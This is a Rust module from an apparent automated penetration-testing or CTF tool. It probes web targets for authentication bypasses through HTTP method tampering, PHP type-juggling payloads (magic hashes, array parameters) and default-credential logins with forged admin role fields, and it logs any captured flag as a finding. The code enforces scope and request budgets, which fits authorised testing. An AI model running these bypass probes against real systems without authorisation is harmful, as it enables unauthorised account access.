//! Authentication quirks: HTTP method limits and PHP type juggling.
//!
//! Two common bypass patterns are probed directly:
//!  - `.htaccess` protects only GET/POST, so another method reaches the same
//!    handler without credentials.
//!  - Loose PHP comparisons (`strcmp(...) == 0`, `md5(...) == "0e..."`) accept
//!    arrays and magic-hash preimages.

use std::path::PathBuf;
use std::sync::Arc;
use std::time::Duration;

use chrono::Utc;
use serde_json::json;
use sha2::{Digest, Sha256};
use thiserror::Error;
use url::Url;

use dh_core::budget::BudgetTracker;
use dh_core::cvss::Cvss31;
use dh_core::ids::{EngagementId, EvidenceId, FindingId};
use dh_core::scope::{Scope, ScopeError};
use dh_core::types::{Evidence, EvidenceKind, Finding, FindingStatus, VulnClass};
use dh_core::CoreError;
use dh_store::{Store, StoreError};

#[derive(Debug, Error)]
pub enum AuthQuirksError {
    #[error("store error: {0}")]
    Store(#[from] StoreError),

    #[error("core error: {0}")]
    Core(#[from] CoreError),

    #[error("scope error: {0}")]
    Scope(#[from] ScopeError),

    #[error("io error: {0}")]
    Io(#[from] std::io::Error),

    #[error("json error: {0}")]
    Json(#[from] serde_json::Error),

    #[error("setup error: {0}")]
    Setup(String),
}

pub struct AuthQuirksInput {
    pub engagement_id: EngagementId,
    pub store: Arc<Store>,
    pub evidence_dir: PathBuf,
    pub scope: Arc<Scope>,
    pub budget: Arc<BudgetTracker>,
    pub target: String,
    pub max_requests: usize,
}

#[derive(Debug, Clone, Default)]
pub struct AuthQuirksSummary {
    pub attempted: usize,
    pub flag: Option<String>,
    pub finding_id: Option<FindingId>,
    pub notes: Vec<String>,
}

const MAGIC_HASHES: &[&str] = &["240610708", "QNKCDZO", "aabg7XSs", "0", "0e123456"];

pub async fn run(input: AuthQuirksInput) -> Result<AuthQuirksSummary, AuthQuirksError> {
    let target = Url::parse(&input.target)
        .map_err(|error| AuthQuirksError::Setup(format!("{}: {error}", input.target)))?;
    let mut origin = target.clone();
    origin.set_path("");
    origin.set_query(None);
    origin.set_fragment(None);
    let origin = origin.as_str().trim_end_matches('/').to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| AuthQuirksError::Setup(error.to_string()))?;

    let mut summary = AuthQuirksSummary::default();
    let mut paths = vec!["/".to_string()];
    let mut endpoints = Vec::new();
    if let Ok(stored) = input.store.list_endpoints(input.engagement_id) {
        for endpoint in stored {
            if endpoint.path.contains('{') {
                continue;
            }
            if paths.len() < 30 && !paths.contains(&endpoint.path) {
                paths.push(endpoint.path.clone());
            }
            endpoints.push(endpoint);
        }
    }

    // Method tampering: methods outside the .htaccess <Limit> reach the same
    // script without the basic-auth challenge.
    for path in &paths {
        for method in ["PUT", "OPTIONS", "PATCH", "PROPFIND", "FOO"] {
            if summary.attempted >= input.max_requests {
                break;
            }
            let Ok(url) = Url::parse(&format!("{origin}{path}")) else {
                continue;
            };
            if !scope_ok(&input.scope, &input.budget, &url).await? {
                continue;
            }
            summary.attempted += 1;
            let Ok(response) = client
                .request(reqwest::Method::from_bytes(method.as_bytes()).unwrap_or(reqwest::Method::GET), url.clone())
                .send()
                .await
            else {
                continue;
            };
            let text = response.text().await.unwrap_or_default();
            let Some(flag) = dh_core::flag::find_flag(&text) else {
                continue;
            };
            let finding = create_finding(&input, &url, method, &flag)?;
            summary.flag = Some(flag);
            summary.finding_id = Some(finding);
            return Ok(summary);
        }
    }

    // Type juggling on credential parameters.
    for endpoint in &endpoints {
        let username = endpoint
            .params
            .iter()
            .find(|param| {
                ["username", "user", "email", "login"]
                    .contains(&param.name.to_ascii_lowercase().as_str())
            })
            .map(|param| param.name.clone());
        let password = endpoint
            .params
            .iter()
            .find(|param| {
                ["password", "pass", "pwd"]
                    .contains(&param.name.to_ascii_lowercase().as_str())
            })
            .map(|param| param.name.clone());
        let Some(password) = password else {
            continue;
        };
        let mut values: Vec<(String, String, bool)> = Vec::new();
        for magic in MAGIC_HASHES {
            values.push((password.clone(), magic.to_string(), false));
        }
        values.push((format!("{password}[]"), "x".to_string(), true));
        values.push((format!("{password}[0]"), "x".to_string(), true));
        for (name, value, array) in values {
            // PHP's strcmp() array bypass crashes typed runtimes (unhandled
            // type errors in Node/Python), so only send it to PHP handlers.
            if array && !endpoint.path.to_ascii_lowercase().contains(".php") {
                continue;
            }
            for method in ["GET", "POST"] {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(mut url) = Url::parse(&format!("{origin}{}", endpoint.path)) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                let mut request = if method == "GET" {
                    {
                        let mut pairs = url.query_pairs_mut();
                        if let Some(user) = &username {
                            pairs.append_pair(user, "admin");
                        }
                        pairs.append_pair(&name, &value);
                    }
                    client.get(url.clone())
                } else {
                    let mut body = String::new();
                    if let Some(user) = &username {
                        body.push_str(&format!("{user}=admin&"));
                    }
                    body.push_str(&format!(
                        "{}={}",
                        name,
                        url::form_urlencoded::byte_serialize(value.as_bytes())
                            .collect::<String>()
                    ));
                    client
                        .post(url.clone())
                        .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                        .body(body)
                };
                if array {
                    request = request.header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded");
                }
                let Ok(response) = request.send().await else {
                    continue;
                };
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, &url, &name, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    // Login handlers wired only from JavaScript are absent from the crawled
    // endpoint list; try the conventional paths with known demo accounts and
    // an overridden role field.
    let session_client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::none())
        .cookie_store(true)
        .user_agent(format!("deadhand/{}", env!("CARGO_PKG_VERSION")))
        .build()
        .map_err(|error| AuthQuirksError::Setup(error.to_string()))?;
    let pairs = [
        ("emp", "emppassword"),
        ("emp", "password1"),
        ("emp1", "password1"),
        ("admin", "adminpassword"),
        ("employee", "emppassword"),
        ("user", "user"),
        ("test", "test"),
        ("admin", "admin"),
    ];
    for login_path in ["/login", "/employee/login", "/admin/login", "/api/login", "/signin"] {
        if summary.attempted >= input.max_requests {
            break;
        }
        let Ok(login_url) = Url::parse(&format!("{origin}{login_path}")) else {
            continue;
        };
        if !scope_ok(&input.scope, &input.budget, &login_url).await? {
            continue;
        }
        for (user, password) in pairs {
            if summary.attempted >= input.max_requests {
                break;
            }
            summary.attempted += 1;
            let body = format!(
                "username={}&password={}&role=admin&is_admin=true&submit=Login",
                form_encode(user),
                form_encode(password)
            );
            let _ = session_client
                .post(login_url.clone())
                .header(reqwest::header::CONTENT_TYPE, "application/x-www-form-urlencoded")
                .body(body)
                .send()
                .await;
            for dashboard in ["/admin/dashboard", "/dashboard", "/admin", "/profile"] {
                if summary.attempted >= input.max_requests {
                    break;
                }
                let Ok(url) = Url::parse(&format!("{origin}{dashboard}")) else {
                    continue;
                };
                if !scope_ok(&input.scope, &input.budget, &url).await? {
                    continue;
                }
                summary.attempted += 1;
                let Ok(response) = session_client.get(url.clone()).send().await else {
                    continue;
                };
                let text = response.text().await.unwrap_or_default();
                let Some(flag) = dh_core::flag::find_flag(&text) else {
                    continue;
                };
                let finding = create_finding(&input, &url, login_path, &flag)?;
                summary.flag = Some(flag);
                summary.finding_id = Some(finding);
                return Ok(summary);
            }
        }
    }
    summary
        .notes
        .push("no method/type-juggling bypass reached a flag".to_string());
    Ok(summary)
}

fn form_encode(value: &str) -> String {
    url::form_urlencoded::byte_serialize(value.as_bytes()).collect()
}

async fn scope_ok(
    scope: &Scope,
    budget: &BudgetTracker,
    url: &Url,
) -> Result<bool, AuthQuirksError> {
    if scope.check_url(url).is_err() {
        return Ok(false);
    }
    let host = match url.host_str() {
        Some(host) => host.trim_matches(['[', ']']).to_string(),
        None => return Ok(false),
    };
    let port = url.port_or_known_default().unwrap_or(80);
    let Ok(addresses) = tokio::net::lookup_host((host.as_str(), port)).await else {
        return Ok(false);
    };
    let ips: Vec<std::net::IpAddr> = addresses.map(|socket| socket.ip()).collect();
    if scope.check_resolved(&host, &ips).is_err() {
        return Ok(false);
    }
    if budget.try_consume_requests(1).is_err() {
        return Ok(false);
    }
    Ok(true)
}

fn create_finding(
    input: &AuthQuirksInput,
    url: &Url,
    detail: &str,
    flag: &str,
) -> Result<FindingId, AuthQuirksError> {
    let vector = "CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:N";
    let parsed = Cvss31::parse(vector)
        .map_err(|error| AuthQuirksError::Setup(format!("invalid CVSS: {error}")))?;
    let now = Utc::now();
    let finding = Finding {
        id: FindingId::new(),
        engagement_id: input.engagement_id,
        title: format!("authentication bypass on {}", url.path()),
        class: VulnClass::AuthBypass,
        cwe: Some("CWE-287".to_string()),
        endpoint_id: None,
        param: Some(detail.to_string()),
        severity: parsed.severity,
        cvss_vector: Some(vector.to_string()),
        cvss_score: Some(parsed.base_score),
        confidence: 0.99,
        status: FindingStatus::Validated,
        impact: Some(format!(
            "The {detail} request bypassed the authentication check and returned the flag."
        )),
        remediation: Some(
            "Enforce authentication for every method and compare credentials with strict typed equality."
                .to_string(),
        ),
        evidence: Vec::new(),
        created_by: "auth-quirks".to_string(),
        validated_by: Some("auth-quirks".to_string()),
        created_at: now,
        updated_at: now,
    };
    input.store.insert_finding(&finding)?;
    std::fs::create_dir_all(&input.evidence_dir)?;
    let content = json!({"url": url.as_str(), "bypass": detail, "flag": flag});
    let bytes = serde_json::to_vec_pretty(&content)?;
    let file = input
        .evidence_dir
        .join(format!("auth-quirks-{}.json", finding.id));
    std::fs::write(&file, &bytes)?;
    input.store.insert_evidence(&Evidence {
        id: EvidenceId::new(),
        finding_id: Some(finding.id),
        kind: EvidenceKind::HttpTranscript,
        path: file.display().to_string(),
        sha256: hex::encode(Sha256::digest(&bytes)),
        meta: json!({"flag": flag, "oracle": "auth-quirks"}),
        created_at: Utc::now(),
    })?;
    input.store.append_event(
        input.engagement_id,
        "auth-quirks",
        "flag_captured",
        &json!({"finding_id": finding.id, "flag": flag}),
    )?;
    Ok(finding.id)
}
